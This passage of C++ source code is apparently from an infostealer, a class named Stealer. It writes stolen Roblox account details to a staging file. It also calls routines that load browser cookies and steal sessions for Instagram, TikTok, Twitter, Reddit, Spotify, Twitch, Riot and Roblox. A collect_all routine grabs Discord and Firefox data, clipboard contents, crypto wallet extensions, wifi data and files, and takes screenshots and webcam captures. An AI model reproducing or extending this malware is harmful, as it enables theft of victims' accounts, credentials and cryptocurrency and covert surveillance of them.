    if (!name.empty()) out += L"Username: " + s2ws(name) + L"\r\n";
    if (!display.empty()) out += L"Display Name: " + s2ws(display) + L"\r\n";
    if (!id.empty()) out += L"ID: " + s2ws(id) + L"\r\n";
    out += L"\r\n";
    data.roblox_accounts = out;
    append_utf8_file(join_path(staging_dir, L"roblox.txt"), out);
}

// ===== session orchestrator =====

void Stealer::collect_sessions() {
    load_cookies();
    steal_instagram();
    steal_tiktok();
    steal_twitter();
    steal_reddit();
    steal_spotify();
    steal_twitch();
    steal_riot();
    steal_roblox();
}

// ===== collect all =====

bool Stealer::collect_all() {
    collect_system_info();
    collect_discord();
    collect_antivirus();
    collect_firefox();
    collect_session_files();
    collect_interesting_files();
    collect_clipboard();
    collect_growtopia();
    collect_sys_commands();
    collect_crypto_extensions();
    collect_wifi();
    take_screenshot();
    take_webcam();
    return true;
}
